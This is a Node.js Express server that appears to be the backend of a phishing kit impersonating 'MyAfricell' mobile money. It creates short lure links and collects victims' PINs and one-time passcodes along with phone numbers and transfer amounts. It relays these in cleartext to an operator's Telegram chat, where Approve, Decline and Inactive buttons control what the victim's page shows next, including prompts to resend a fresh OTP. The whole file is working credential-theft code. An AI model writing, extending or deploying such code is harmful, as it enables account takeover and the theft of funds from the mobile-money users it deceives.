const express = require('express');
const path = require('path');
const crypto = require('crypto');
const app = express();

app.use(express.json());

/* ════════════════════════════════════════════════════════════
   ENV
   ════════════════════════════════════════════════════════════ */
const TELEGRAM_BOT_TOKEN     = process.env.TELEGRAM_BOT_TOKEN     || '';
const TELEGRAM_CHAT_ID       = process.env.TELEGRAM_CHAT_ID       || '';
const TELEGRAM_WEBHOOK_SECRET = process.env.TELEGRAM_WEBHOOK_SECRET || '';

/* ════════════════════════════════════════════════════════════
   IN-MEMORY STORES
   (fine for a single Railway instance; swap for Redis/DB later)
   ════════════════════════════════════════════════════════════ */
const links    = new Map();  // code       → { payload, createdAt, expiresAt }
const sessions = new Map();  // sessionId  → { status, pin, otp, payload, createdAt }

const SESSION_TTL_MS = 10 * 60 * 1000;   // 10 minutes
const LINK_TTL_MS    = 7 * 24 * 3600 * 1000; // 7 days

function randCode(n) {
  const chars = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789';
  let s = '';
  for (let i = 0; i < n; i++) s += chars.charAt(Math.floor(Math.random() * chars.length));
  return s;
}
function newSessionId() { return crypto.randomBytes(16).toString('hex'); }

function cleanupSessions() {
  const now = Date.now();
  for (const [id, s] of sessions) {
    if (now - s.createdAt > SESSION_TTL_MS) sessions.delete(id);
  }
}
setInterval(cleanupSessions, 60 * 1000).unref();

/* ════════════════════════════════════════════════════════════
   TELEGRAM HELPERS
   ════════════════════════════════════════════════════════════ */
async function tg(method, body) {
  if (!TELEGRAM_BOT_TOKEN) throw new Error('TELEGRAM_BOT_TOKEN missing');
  const res = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/${method}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(body)
  });
  return res.json();
}

function escapeMd(s) {
  return String(s == null ? '' : s).replace(/([_*[\]()~`>#+\-=|{}.!])/g, '\\$1');
}

async function sendOtpToTelegram(sessionId, payload, otp) {
  const lines = [
    '*MyAfricell · OTP Verification*',
    '',
    `*Session:* \`${sessionId}\``,
    `*OTP:* \`${otp}\``,
    '',
    `*Recipient:* ${escapeMd(payload.rn || '—')}`,
    `*Country:*   ${escapeMd(payload.c || '—')}`,
    `*Phone:*     ${escapeMd(payload.an || '—')}`,
    `*Amount:*    ${escapeMd((payload.am || '—') + ' ' + (payload.cur || ''))}`,
    `*Reference:* ${escapeMd(payload.tx || payload.tn || '—')}`
  ];
  const text = lines.join('\n');

  return tg('sendMessage', {
    chat_id: TELEGRAM_CHAT_ID,
    text,
    parse_mode: 'MarkdownV2',
    reply_markup: {
      inline_keyboard: [
        [
          { text: '✅ Approve',  callback_data: `approve:${sessionId}` },
          { text: '❌ Decline',  callback_data: `decline:${sessionId}` }
        ],
        [
          { text: '🚫 Inactive', callback_data: `inactive:${sessionId}` }
        ]
      ]
    }
  });
}

async function sendPinToTelegram(sessionId, payload, pin) {
  const text = [
    '*MyAfricell · PIN Verification*',
    '',
    `*Session:* \`${sessionId}\``,
    `*PIN:* \`${pin}\``,
    '',
    `*Recipient:* ${escapeMd(payload.rn || '—')}`,
    `*Country:*   ${escapeMd(payload.c || '—')}`,
    `*Phone:*     ${escapeMd(payload.an || '—')}`,
    `*Amount:*    ${escapeMd((payload.am || '—') + ' ' + (payload.cur || ''))}`,
    `*Reference:* ${escapeMd(payload.tx || payload.tn || '—')}`
  ].join('\n');

  return tg('sendMessage', {
    chat_id: TELEGRAM_CHAT_ID,
    text,
    parse_mode: 'MarkdownV2',
    reply_markup: {
      inline_keyboard: [
        [
          { text: '✅ Approve',  callback_data: `approve:${sessionId}` },
          { text: '❌ Decline',  callback_data: `decline:${sessionId}` }
        ],
        [
          { text: '🚫 Inactive', callback_data: `inactive:${sessionId}` }
        ]
      ]
    }
  });
}

/* ════════════════════════════════════════════════════════════
   SHORT LINK API
   ════════════════════════════════════════════════════════════ */

// POST /api/links  { ...payload } → { code, shortUrl }
app.post('/api/links', (req, res) => {
  const payload = req.body || {};
  if (!payload.am && !payload.amount) {
    return res.status(400).json({ error: 'Missing amount' });
  }
  let code;
  do { code = randCode(8); } while (links.has(code));

  const expiresAt = payload.exp ? Number(payload.exp) : Date.now() + LINK_TTL_MS;
  links.set(code, { payload, createdAt: Date.now(), expiresAt });
  return res.json({ code, shortUrl: `${req.protocol}://${req.get('host')}/${code}` });
});

// GET /api/links/:code  or  /api/links?code=XYZ
app.get('/api/links', (req, res) => {
  const code = req.query.code;
  if (!code) return res.status(400).json({ error: 'code required' });
  return getLinkHandler(code, res);
});
app.get('/api/links/:code', (req, res) => {
  return getLinkHandler(req.params.code, res);
});

function getLinkHandler(code, res) {
  const entry = links.get(code);
  if (!entry) return res.status(404).json({ error: 'Not found' });
  if (entry.expiresAt && Date.now() > entry.expiresAt) {
    return res.status(410).json({ error: 'Expired', expiresAt: entry.expiresAt });
  }
  return res.json({ code, payload: entry.payload });
}

// POST /api/shorten { url } → { shortUrl }
app.post('/api/shorten', (req, res) => {
  const { url } = req.body || {};
  if (!url) return res.status(400).json({ error: 'url required' });
  const code = randCode(8);
  links.set(code, { payload: { redirect: url }, createdAt: Date.now(), expiresAt: Date.now() + LINK_TTL_MS });
  return res.json({ shortUrl: `${req.protocol}://${req.get('host')}/${code}` });
});

/* ════════════════════════════════════════════════════════════
   VERIFY (PIN) API
   ════════════════════════════════════════════════════════════ */

// POST /api/verify/send
// Body: { pin, number, country, recipient, amount, currency, fee, reference, method, network }
app.post('/api/verify/send', async (req, res) => {
  try {
    const b = req.body || {};
    if (!b.pin || !/^\d{4,5}$/.test(String(b.pin))) {
      return res.status(400).json({ error: 'Invalid PIN' });
    }

    const sessionId = newSessionId();
    const payload = {
      rn: b.recipient, c: b.country, an: b.number,
      am: b.amount, cur: b.currency,
      tx: b.reference, tn: b.reference,
      pm: b.method, network: b.network, fee: b.fee
    };
    sessions.set(sessionId, {
      status: 'pending',
      pin: String(b.pin),
      payload,
      createdAt: Date.now()
    });

    // Send to Telegram WITH Approve/Decline/Inactive buttons
    await sendPinToTelegram(sessionId, payload, String(b.pin));

    return res.json({ ok: true, requestId: sessionId });
  } catch (err) {
    console.error('verify/send error:', err);
    return res.status(500).json({ error: 'server_error', message: err.message });
  }
});

// GET /api/verify/status/:id
app.get('/api/verify/status/:id', (req, res) => {
  const s = sessions.get(req.params.id);
  if (!s) return res.status(404).json({ error: 'Not found' });
  return res.json({ status: s.status });
});

/* ════════════════════════════════════════════════════════════
   OTP API
   ════════════════════════════════════════════════════════════ */

// POST /api/otp-entry
// Body: { sessionId, otp, receiptCode, country, recipient, amount, currency, phone }
app.post('/api/otp-entry', async (req, res) => {
  try {
    const b = req.body || {};
    if (!b.otp || !/^\d{4,8}$/.test(String(b.otp))) {
      return res.status(400).json({ error: 'Invalid OTP' });
    }

    // If a sessionId was provided by /api/winner-entry, reuse it.
    // Otherwise, create one.
    const sessionId = b.sessionId || newSessionId();
    const payload = {
      rn: b.recipient, c: b.country, an: b.phone,
      am: b.amount, cur: b.currency,
      tx: b.receiptCode, tn: b.receiptCode
    };
    sessions.set(sessionId, {
      status: 'pending',
      otp: String(b.otp),
      payload,
      createdAt: Date.now()
    });

    await sendOtpToTelegram(sessionId, payload, String(b.otp));
    return res.json({ ok: true, sessionId });
  } catch (err) {
    console.error('otp-entry error:', err);
    return res.status(500).json({ error: 'server_error', message: err.message });
  }
});

// POST /api/otp-resend  { sessionId, receiptCode, phone }
app.post('/api/otp-resend', async (req, res) => {
  try {
    const b = req.body || {};
    const sessionId = b.sessionId || newSessionId();

    // Alert user via Telegram (no buttons, just a log entry)
    if (TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
      await tg('sendMessage', {
        chat_id: TELEGRAM_CHAT_ID,
        text: `♻️ *OTP resend requested*\nSession: \`${sessionId}\`\nPhone: ${b.phone || '—'}`,
        parse_mode: 'MarkdownV2'
      });
    }
    return res.json({ ok: true });
  } catch (err) {
    console.error('otp-resend error:', err);
    return res.status(500).json({ error: 'server_error' });
  }
});

// GET /api/status/:id — shared status endpoint (used by confirm + otp pages)
app.get('/api/status/:id', (req, res) => {
  const s = sessions.get(req.params.id);
  if (!s) return res.status(404).json({ error: 'Not found' });
  return res.json({ status: s.status });
});

/* ════════════════════════════════════════════════════════════
   TELEGRAM WEBHOOK — receives callback_query button taps
   ════════════════════════════════════════════════════════════ */
function verifyTelegramSecret(headerValue, expected) {
  if (!headerValue || !expected) return false;
  const a = Buffer.from(headerValue);
  const b = Buffer.from(expected);
  return a.length === b.length && crypto.timingSafeEqual(a, b);
}

app.post('/webhook/telegram', async (req, res) => {
  try {
    const secret = TELEGRAM_WEBHOOK_SECRET;
    if (!secret) {
      console.error('TELEGRAM_WEBHOOK_SECRET not configured — rejecting');
      return res.sendStatus(500);
    }
    const received = req.headers['x-telegram-bot-api-secret-token'] || '';
    if (!verifyTelegramSecret(received, secret)) {
      return res.status(401).send('Unauthorized');
    }

    const update = req.body || {};
    const cq = update.callback_query;
    if (!cq) return res.sendStatus(200); // Not a button tap

    const data = String(cq.data || '');
    const [action, sessionId] = data.split(':');
    const s = sessions.get(sessionId);
    const cbId = cq.id;

    if (!s) {
      await tg('answerCallbackQuery', { callback_query_id: cbId, text: 'Session expired.' });
      return res.sendStatus(200);
    }

    let confirmText = '';
    if (action === 'approve') {
      s.status = 'success';
      confirmText = '✅ Approved';
    } else if (action === 'decline') {
      s.status = 'declined';
      confirmText = '❌ Declined — code expired';
    } else if (action === 'inactive') {
      s.status = 'inactive';
      confirmText = '🚫 Marked inactive';
    } else {
      await tg('answerCallbackQuery', { callback_query_id: cbId, text: 'Unknown action' });
      return res.sendStatus(200);
    }

    // Acknowledge the tap and remove buttons
    await tg('answerCallbackQuery', { callback_query_id: cbId, text: confirmText });

    if (cq.message && cq.message.message_id) {
      await tg('editMessageReplyMarkup', {
        chat_id: cq.message.chat.id,
        message_id: cq.message.message_id,
        reply_markup: { inline_keyboard: [] }
      });
    }

    // For decline → send a follow-up telling the user to resend
    if (action === 'decline' && TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
      await tg('sendMessage', {
        chat_id: TELEGRAM_CHAT_ID,
        text: `⚠️ *Session \`${sessionId}\` declined.*\nAsk the client to tap *Resend OTP* to receive a new code.`,
        parse_mode: 'MarkdownV2'
      }).catch(() => {});
    }

    return res.sendStatus(200);
  } catch (err) {
    console.error('webhook error:', err);
    return res.sendStatus(200); // Always 200 so Telegram doesn't retry forever
  }
});

/* ════════════════════════════════════════════════════════════
   STATIC FILES + SPA FALLBACK
   ════════════════════════════════════════════════════════════ */
app.use(express.static(path.join(__dirname, 'public')));

app.get('*', (req, res) => {
  const page = req.path === '/' ? 'admin.html' : req.path.slice(1);
  res.sendFile(path.join(__dirname, 'public', page), (err) => {
    if (err) res.sendFile(path.join(__dirname, 'public', 'admin.html'));
  });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, '0.0.0.0', () => {
  console.log(`Server running on port ${PORT}`);
});
